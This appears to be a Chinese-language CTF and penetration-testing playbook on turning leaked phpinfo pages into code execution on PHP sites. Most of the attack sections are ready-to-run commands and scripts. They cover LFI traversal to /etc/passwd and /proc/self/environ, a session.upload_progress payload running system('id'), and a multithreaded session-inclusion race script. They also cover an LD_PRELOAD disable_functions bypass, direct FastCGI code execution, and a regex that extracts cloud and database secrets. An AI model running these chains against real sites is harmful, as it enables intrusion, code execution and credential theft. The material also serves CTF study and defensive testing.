---
title: phpinfo 信息泄露与提权拼图
categories: ["web"]
topics: ["phpinfo 字段价值", "phpinfo 配合 LFI", "PHP-FPM 状态页", "临时文件与 session 利用", "信息拼图"]
signals: ["phpinfo.php", "disable_functions", "open_basedir", "PHP-FPM status", "session.save_path"]
load_when: 目标为 PHP 站点，存在 phpinfo.php / test.php 泄露，或已有 LFI 需要确定可读路径与可控临时文件
---

# phpinfo 信息泄露与提权拼图

> **适用版本**：PHP 5.4–8.3、PHP-FPM 5.3+、Apache 2.4 + mod_php、Nginx + fastcgi_pass（字段差异已标注）
> **最后更新**：2026-12-06
> **覆盖**：phpinfo 探测 → 关键字段解读 → 配合 LFI 的三条路径（临时文件/session/日志）→ PHP-FPM 状态页 → 配置差异泄露 → CTF 信息拼图
> **参考**：见文末「参考来源」

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：`/phpinfo.php`、`/info.php`、`/test.php`、`/i.php`、`/phpinfo/` 返回紫色表格页，含 `PHP Version`、`Configuration File (php.ini) Path` 等段落。命中后不要急着找 RCE，先把字段抄全——phpinfo 的价值在于它是「目标 PHP 运行时的完整快照」。

5 分钟命令清单（bash）：

```bash
T=http://TARGET
for p in /phpinfo.php /info.php /i.php /test.php /php.php /p.php \
         /phpinfo/ /admin/phpinfo.php /debug.php /status.php \
         /fpm-status /status /ping /php-fpm/status /fpm/status; do
  printf '%-4s %s\n' "$(curl -s -o /dev/null -w '%{http_code}' "$T$p")" "$p"
done
# 命中后抓全文（phpinfo 页面大，务必落盘）
curl -s "$T/phpinfo.php" -o phpinfo.html && wc -c phpinfo.html
```

| 现象 | 推断 |
| --- | --- |
| `Server API` 为 `FPM/FastCGI` | Nginx/Apache + PHP-FPM，可试 status 页与 FPM 攻击面 |
| `Server API` 为 `Apache 2.0 Handler` | mod_php，`.htaccess` 可能可控，日志路径固定 |
| `Loaded Configuration File` 为 `(none)` | 无 php.ini，全用默认值，`disable_functions` 通常为空 |
| `DOCUMENT_ROOT` 与实际站点路径不一致 | 存在软链/多站点，路径穿越与 LFI 定位要用真实值 |
| `disable_functions` 非空且含 `exec,system,shell_exec` | 需绕过（LD_PRELOAD、FPM、FFI、蚁剑插件） |
| `open_basedir` 有值 | LFI 被限制在目录内，需先找突破口或利用 `/proc` |
| `session.save_path` 可见（如 `/var/lib/php/sessions`） | LFI 打 session 文件的第一步已具备 |
| `file_uploads` 为 On 且 `upload_tmp_dir` 空 | 默认 `/tmp`，可试临时文件包含 |

## 核心知识点

### 关键字段逐个解读

- `disable_functions`：决定能不能直接命令执行。空 → 直接 `system`；含 `exec,passthru,shell_exec,system,proc_open,popen` → 考虑 `putenv`+`mail`、`LD_PRELOAD`、`imap_open`、`pcntl`、`FFI`（PHP≥7.4 需 `ffi.enable=true`）、`/proc/self/mem`。注意该字段只作用于 PHP 层，若能写 `.so` 并触发 `putenv`，仍可执行。
- `open_basedir`：限制 `include`/`file_get_contents` 的文件范围。有值时要找「配置外但仍可读」的通道：`/proc/self/root/...` 在部分内核/配置下仍被拦；`glob://`、`php://filter` 不绕过目录限制。真正绕过常见于「另一个 vhost 无限制」或 `ini_set('open_basedir',...)` 可用（需 `disable_functions` 不含相关项）。
- `DOCUMENT_ROOT`：站点根的真实绝对路径。LFI 找配置文件（`../config.php`、`/etc/nginx/conf.d/site.conf`）时，用它与 `SCRIPT_FILENAME` 推算层级，避免盲猜 `../` 次数。
- `session.save_path`：session 文件目录。LFI 包含 session 的标准前置条件。若为空，PHP 用 `sys_get_temp_dir()`（通常 `/tmp`）。
- `Loaded Configuration File`：php.ini 路径。若可读（配合 LFI），能拿到全部指令原文，比 phpinfo 更完整（含注释掉的配置）。`Scan this dir for additional .ini files` 指向 `conf.d`，多个 ini 叠加时以这里为准。
- 补充高价值字段：`upload_tmp_dir`、`upload_max_filesize`、`allow_url_include`（On 则可 RFI）、`allow_url_fopen`、`session.upload_progress.enabled`（配合 LFI 写 session 的关键）、`log_errors` + `error_log`（日志包含的目标路径）、`extension_dir`（写 so 的落地目录）、`$_SERVER['SCRIPT_FILENAME']`、`Environment` 段的 `PATH` 与云厂商变量。

### phpinfo 配合 LFI 的三条路径

**路径 A：临时文件包含（upload tmp）**。PHP 处理上传时把文件写到 `upload_tmp_dir`（默认 `/tmp`），脚本结束后删除，但**在脚本执行期间文件存在**。经典打法：构造一个「上传接口 + LFI」组合，或用 `php://input` 让同一请求既上传又包含（需 `allow_url_include`/`enable_post_data_reading` 配合，成功率视配置）。CTF 里更常见的是给一个文件上传点（即使只允许图片），上传后立刻用 LFI 包含 `/tmp/phpXXXXXX`，竞速命中。工具 `lfi_phpinfo_tempfile`（见模板）用多线程在 phpinfo 泄露的 tmp 目录中爆破文件名。

**路径 B：session 文件包含**。先确认 `session.save_path`，再通过任意能写 session 的入口（登录、`$_SESSION['x']=$_GET['x']` 型代码、或 `session.upload_progress`）把 payload 写进 `sess_<PHPSESSID>`，然后 LFI 包含 `/var/lib/php/sessions/sess_xxx`。`session.upload_progress.enabled=On`（默认 On）时，只要发一个带 `PHP_SESSION_UPLOAD_PROGRESS` 字段的 multipart 请求，PHP 就会自动把进度信息写进 session，**无需目标代码**——这是最通用的写 session 手法（已验证于 PHP 7.x/8.x 默认配置）。

**路径 C：日志包含**。phpinfo 的 `error_log` 给出错误日志路径（如 `/var/log/php_errors.log`），Apache 的 `access.log`/`error.log` 路径可从 `SERVER_SOFTWARE` 与默认布局推断（Debian `/var/log/apache2/access.log`，CentOS `/var/log/httpd/access_log`）。往 UA 或路径里写 `<?php ...?>`，再 LFI 包含。Nginx 默认 `access_log` 含 URL 编码，需注意 payload 中的 `<`、`?` 会被转义（`%3C`），因此 Nginx 日志包含常用「路径中写 payload 且不含特殊字符」的变体，或用 error.log 更可靠。

### PHP-FPM 状态页与攻击面

`pm.status_path = /status` 时，访问 `/status?full` 返回进程池状态：`pool` 名、`process manager`（static/dynamic/ondemand）、`accepted conn`、`listen queue`、每个 worker 的 PID、状态（Idle/Busy）、**当前正在执行的脚本路径**（`request uri`）。泄露价值：① 暴露 `pool` 名与 `listen` 地址（Unix socket 路径 `/run/php/php8.1-fpm.sock`），为 SSRF 打 FPM 提供目标；② `request uri` 暴露内网探活与后台路径；③ 若同时存在 SSRF，可构造 FastCGI 协议包打 `php-fpm:9000` 执行任意代码（`SCRIPT_FILENAME` + `PHP_VALUE` 注入 `auto_prepend_file`）。`/ping` 返回 `pong` 只证明存活。另注意 `pm.status_path` 若为 `/fpm-status` 之类非默认值，用字典扫。

### 配置差异泄露

phpinfo 会暴露「本不该暴露」的运行时差异：① `Environment` 段出现 `AWS_ACCESS_KEY_ID`、`KUBERNETES_SERVICE_HOST`、`DB_PASSWORD`（容器把 secret 注入环境变量时直接泄露）；② `PHP Variables` 段回显 `$_SERVER`，含 `HTTP_X_FORWARDED_FOR`、`REMOTE_ADDR`，可判断是否有反代、真实内网网段；③ `apache2handler` 段的 `Loaded Modules` 暴露 `mod_security`、`mod_rewrite`，影响绕过策略；④ `mysqlnd`/`mysqli` 段暴露 `Client API version`，配合报错可推断数据库版本；⑤ `Core` 段的 `memory_limit`、`max_execution_time` 决定竞速脚本的时间预算（临时文件包含要在此时间内完成）；⑥ `Zend Extension` 段暴露 Xdebug 版本——若 `xdebug.mode=debug` 且端口开放，可直接接调试器。CTF 中常把 flag 拆成几段，分别藏在 `phpinfo` 的 `Environment`、某个注释、某个文件里，需要拼图。

### CTF 中的信息拼图套路

典型多段题：phpinfo 给出 `open_basedir` 与 `session.save_path` → LFI 读 `/proc/self/environ` 得第一段 → session 包含得第二段 → 读 `php.ini` 得 `disable_functions` 判定能否写 so → 最终 RCE 读末段。解题顺序建议：**先抄 phpinfo 全文归档**，再按「能读什么 → 能写什么 → 能执行什么」三层推进。若题目只给 phpinfo 而无 LFI，重点转向环境变量、`$_SERVER` 中的可疑 header、以及 `Loaded Configuration File` 指向的可猜测路径（配合任意文件读取点）。

## 攻击链与解题流程

### Step 1
**目的**：确认 phpinfo 存在并完整归档。
**命令**：
```bash
T=http://TARGET
curl -s "$T/phpinfo.php" -o phpinfo.html
python3 - <<'PY'
import re,html
h=open('phpinfo.html',encoding='utf-8',errors='replace').read()
t=re.sub(r'<[^>]+>',' ',h); t=html.unescape(t)
for k in ['disable_functions','open_basedir','DOCUMENT_ROOT','session.save_path',
          'Loaded Configuration File','upload_tmp_dir','Server API','allow_url_include',
          'error_log','extension_dir','PHP Version']:
    m=re.search(k+r'\s+(\S.*?)\s{2,}',t,re.S)
    print(f'{k}: {m.group(1).strip() if m else "N/A"}')
PY
```
**前提**：站点存在调试页或未删除的 `phpinfo()`。
**失败分支**：404 → 用常见字典（`/phpinfo.php.bak`、`/info.php~`、`/.phpinfo.php.swp`、`/phpinfo.php.txt`）或从 robots/备份文件找；403 → 试大小写 `PHPINFO.PHP`，或通过 LFI 包含 `php://filter/resource=/var/www/html/phpinfo.php`（若存在 LFI）。

### Step 2
**目的**：据字段判断可用攻击面（读文件 / 写文件 / 执行）。
**命令**：
```bash
grep -iE 'disable_functions|open_basedir|allow_url|file_uploads|session.upload_progress' phpinfo.html | head
# 若能访问 /proc（需已有 LFI 或任意读）
curl -s "$T/?file=/proc/self/environ" | head -c 300
```
**前提**：Step 1 拿到关键字段。
**失败分支**：`disable_functions` 全封 → 走 FPM/LD_PRELOAD/FFI 分支；`open_basedir` 非空 → 先在限内找可写目录（`/tmp` 常被放行）或找可控 session。

### Step 3
**目的**：确认 LFI 可用并定位可控文件。
**命令**：
```bash
# 经典 LFI 试探
curl -s "$T/?file=../../../../etc/passwd" | head -3
curl -s "$T/?file=php://filter/convert.base64-encode/resource=index.php" | base64 -d | head -20
# 确认 session 路径可读（先写 session）
curl -s -c c.txt "$T/" >/dev/null
SID=$(awk '/PHPSESSID/{print $7}' c.txt)
curl -s "$T/?file=../../../../var/lib/php/sessions/sess_$SID" | head -c 200
```
**前提**：存在文件包含参数（`file`、`page`、`path`、`include`、`tpl` 等），且 `allow_url_fopen`/`include` 未被禁。
**失败分支**：`etc/passwd` 读不到 → 换 `php://filter` 确认是否只是前缀拼接（试 `php://filter/convert.base64-encode/resource=index`）；路径被 `str_replace('../')` → 试 `....//`、`..%2f`、`..%252f`、绝对路径。

### Step 4
**目的**：用 session.upload_progress 写入可控内容，再包含。
**命令**：
```bash
# 1) 发带 PHP_SESSION_UPLOAD_PROGRESS 的请求写 session
curl -s "http://TARGET/" -F "PHP_SESSION_UPLOAD_PROGRESS=<?php system('id');?>" \
     -F "file=@/etc/hostname" -H "Cookie: PHPSESSID=ctf123" -o /dev/null
# 2) LFI 包含该 session（路径取自 phpinfo 的 session.save_path）
curl -s "http://TARGET/?file=../../../../var/lib/php/sessions/sess_ctf123" | head -c 200
```
**前提**：`session.upload_progress.enabled=On`（默认）、`session.save_path` 已泄露、LFI 可读该目录。
**失败分支**：session 内容被序列化导致 payload 不执行 → 用 `session.upload_progress.name` 值作为 payload 时注意 PHP 会把值原样存入（已验证 `<?php ...` 可存入）；被 `session.upload_progress.cleanup` 立即清理 → 需在**同一请求**内完成包含（竞速，模板二）或改用其他写点。

### Step 5
**目的**：突破 `disable_functions`，落地执行并取 flag。
**命令**：
```bash
# 若 LD_PRELOAD 可用（需 mail/putenv/imap 之一未禁）
# 1) 上传编译好的 bypass_disablefunc.so 与 .php（内容为 putenv+mail 触发）
curl -s "$T/upload.php" -F "f=@bypass.so" -F "f2=@bypass.php"
# 2) 包含执行
curl -s "$T/?file=/tmp/bypass.php"
# 若无写权限，尝试 FPM 直连
python3 fpm.py -u /index.php -c '<?php echo shell_exec("id");?>' 127.0.0.1 9000
```
**前提**：`extension_dir` 可写或能上传 `.so`；或存在 SSRF 可达 FPM socket/9000。
**失败分支**：无写权限 → 试 `/tmp`（常 777）、session 目录；`mail()` 被禁 → 换 `imap_open` 或 `error_log` 写马；全部不通 → 回退到「只靠 LFI 拼 flag 分段」的纯信息题。

## 常见变体与绕过

- **phpinfo 被删但 LFI 在**：直接 `php://filter/convert.base64-encode/resource=/etc/php/8.1/fpm/php.ini` 读配置，等效于 phpinfo 的关键字段。
- **phpinfo 精简版**：题目自写 `<?php phpinfo(INFO_MODULES);?>` 等参数，只输出部分段；用 `INFO_ALL`（默认）才有 `Environment`。若只见模块表，仍可读 `disable_functions`（在 Core 段，需 `INFO_CONF`）。
- **`phpinfo` 被 WAF 拦**：试 `?=PHPB8B5F2A0-3C92-11d3-A3A9-4C7B08C10000` 这类 phpinfo 特有查询串的绕过（部分 WAF 规则匹配 URL 关键字而非内容），或 POST body 触发。
- **session 竞速变体**：`session.upload_progress.cleanup=On` 时文件秒删，需「一边持续上传一边 LFI 包含」，用多线程把包含请求打满（模板二）。
- **临时文件路径不在 /tmp**：`upload_tmp_dir` 若为自定义路径，phpinfo 会给出；容器里可能是 `/tmp` 但 `open_basedir` 只放行 `/var/www`，此时 session 优先。
- **Nginx 日志转义**：`access_log` 会把 `"`、`<`、`>` 转成 `\x22`，payload 不能直接可用；改用 `error.log`（`fastcgi` 报错会原样记录 `SCRIPT_FILENAME`）或 URL 中放 base64 后由 PHP 解码。
- **phpinfo 里 `_SERVER["argv"]` 泄露**：CLI 模式下才存在；FPM 下看 `$_SERVER` 的 `PATH_INFO` 可判断路由方式（`?` 还是 `/`），影响 LFI 参数拼接。
- **FPM 状态页被禁但 `/ping` 开**：只能判活，转用 SSRF 盲目打 9000 端口（`SCRIPT_FILENAME=/var/www/html/index.php` + `PHP_VALUE`）。
- **`open_basedir` 允许 `/tmp` 不允许 `/var/lib/php/sessions`**：优先临时文件包含，session 路径会被拦。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 | 安装 |
| --- | --- | --- | --- |
| curl | ≥7.68 | 探测与上传 | 系统自带 |
| python3 | ≥3.8 | 解析 phpinfo / 竞速脚本 | 系统自带 |
| lfi_phpinfo_tempfile | 1.0 | tmp 文件竞速包含 | GitHub 单文件脚本 |
| php_filter_chain_generator | 2023+ | 无文件包含 RCE（filter chain） | GitHub 单文件脚本 |
| fpm.py (FPM 攻击脚本) | — | 直连 FastCGI 执行代码 | 常见于 CTF 工具集 |
| arjun | 2.2.x | 找可包含参数 | `pip install arjun` |

### 模板一：phpinfo 关键字段提取

```python
#!/usr/bin/env python3
# 用法: python3 phpdump.py phpinfo.html
import re, sys, html
h = open(sys.argv[1], encoding="utf-8", errors="replace").read()
txt = html.unescape(re.sub(r"<[^>]+>", " ", h))
KEYS = ["PHP Version", "Server API", "Loaded Configuration File",
        "Scan this dir for additional .ini files", "DOCUMENT_ROOT",
        "disable_functions", "disable_classes", "open_basedir",
        "session.save_path", "session.upload_progress.enabled",
        "upload_tmp_dir", "upload_max_filesize", "allow_url_include",
        "allow_url_fopen", "error_log", "log_errors", "extension_dir",
        "SCRIPT_FILENAME", "memory_limit", "max_execution_time"]
for k in KEYS:
    m = re.search(re.escape(k) + r"\s+(.{0,160}?)(?:\s{2,}|$)", txt, re.S)
    v = " ".join(m.group(1).split()) if m else "N/A"
    print(f"{k:38} {v}")
# 环境变量泄露（容器/云）
for m in re.finditer(r"(AWS_\w+|DB_\w+|KUBERNETES_\w+|SECRET\w*)\s+(\S+)", txt):
    print("ENV-LEAK", m.group(1), "=", m.group(2))
```

### 模板二：session.upload_progress 竞速包含

```python
#!/usr/bin/env python3
# 用法: python3 sessrace.py http://target /?file=../../../../var/lib/php/sessions/sess_  payload
# 一边持续上传（写 session），一边高频包含，赌 cleanup 前的窗口
import sys, threading, itertools, requests
base, lfi, payload = sys.argv[1], sys.argv[2], sys.argv[3]
sid = "race" + next(itertools.count().__str__())
stop = False

def writer():
    while not stop:
        try:
            requests.post(base, data={"PHP_SESSION_UPLOAD_PROGRESS": payload},
                          files={"f": ("a.txt", b"A" * 4096)},
                          cookies={"PHPSESSID": sid}, timeout=5)
        except Exception:
            pass

def reader():
    while not stop:
        try:
            r = requests.get(base + lfi + sid, timeout=5)
            if payload[:20] in r.text or "uid=" in r.text:
                print("[HIT]", r.text[:300]); globals().__setitem__("stop", True); return
        except Exception:
            pass

ts = [threading.Thread(target=writer) for _ in range(8)] + \
     [threading.Thread(target=reader) for _ in range(16)]
[t.start() for t in ts]
[t.join(timeout=60) for t in ts]
print("done, hit =", stop)
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 只看 `disable_functions` 就断定不可 RCE | 放弃过早 | 同时看 `putenv`/`mail`/`imap_open`/`ffi.enable`，组合绕过 |
| 把 `open_basedir` 当绝对墙 | 试 `/etc/passwd` 失败即放弃 | 先看 phpinfo 里该值，在限内找可写/可读点 |
| session 路径照抄默认值 | `/var/lib/php/sessions` 404 | 以 phpinfo 的 `session.save_path` 为准，空值则用 `/tmp` |
| 忽略 `session.upload_progress.cleanup` | 包含时文件已删 | 多线程竞速；或先确认 `cleanup=Off` |
| 包含 session 时 payload 被序列化包裹 | 代码不执行 | 用 `php://filter/convert.base64-decode` 包裹时确保 payload 只含 base64 字符 |
| Nginx 日志 payload 被转义 | 包含后无输出 | 查 `access.log` 实际内容确认 `\x3C` 转义，改用 error.log |
| 把 phpinfo 页面当普通 HTML 不落盘 | 后续无法细查 | 必落盘并转文本，避免重复请求（可能被限流/删除） |
| `DOCUMENT_ROOT` 与实际不一致 | LFI 相对路径算错层级 | 用 `SCRIPT_FILENAME` - `DOCUMENT_ROOT` 求得当前脚本相对路径再推算 |

## 进阶方向

- `php_filter_chain_generator`：纯 `php://filter` 链实现任意代码执行，无需写文件（PHP 7.x 已验证，8.x 部分链失效需实测）。
- `open_basedir` 绕过：`glob://` + `DirectoryIterator`、`SplFileInfo`、`chdir` 组合在特定版本可用；容器内 `/proc/self/cwd` 常可绕。
- PHP-FPM 利用：SSRF → FastCGI，`PHP_VALUE` 注入 `auto_prepend_file=php://input` 或 `data://`，需 `allow_url_include`。
- 从 phpinfo 的 `extension_dir` 与可写目录推导 `.so` 落地路径，结合 `LD_PRELOAD` 在 `mail()`/`imap_open()` 触发。
- Xdebug 接管：`xdebug.mode=debug` 且 `xdebug.client_host` 可被覆盖时，接调试会话读源码与变量。
- 多站点交叉：同一 FPM 池服务多 vhost，用 A 站的 LFI 读 B 站的配置与源码（`open_basedir` 未覆盖时直接成功）。
- 容器场景：`/proc/1/environ`、`/proc/self/mountinfo` 读挂载与 secret，phpinfo 的 Environment 段是缩小字典的关键。

## 参考来源

1. PHP 手册：phpinfo() — https://www.php.net/manual/en/function.phpinfo.php（访问于 2026-12-06）
2. PHP 手册：核心 php.ini 指令（disable_functions/open_basedir） — https://www.php.net/manual/en/ini.core.php（访问于 2026-12-06）
3. PHP 手册：Session 上传进度 — https://www.php.net/manual/en/session.upload-progress.php（访问于 2026-12-06）
4. PHP 手册：文件上传 — https://www.php.net/manual/en/features.file-upload.php（访问于 2026-12-06）
5. PHP-FPM 配置参考（pm.status_path） — https://www.php.net/manual/en/install.fpm.configuration.php（访问于 2026-12-06）
6. OWASP WSTG: Test for File Inclusion — https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/11-Testing_for_File_Inclusion（访问于 2026-12-06）
7. php_filter_chain_generator — https://github.com/synacktiv/php_filter_chain_generator（访问于 2026-12-06）
8. HackTricks: PHP Tricks — https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/php-tricks-esp（访问于 2026-12-06）
9. GTFOBins / LD_PRELOAD 绕过 disable_functions 原理 — https://gtfobins.github.io/（访问于 2026-12-06）
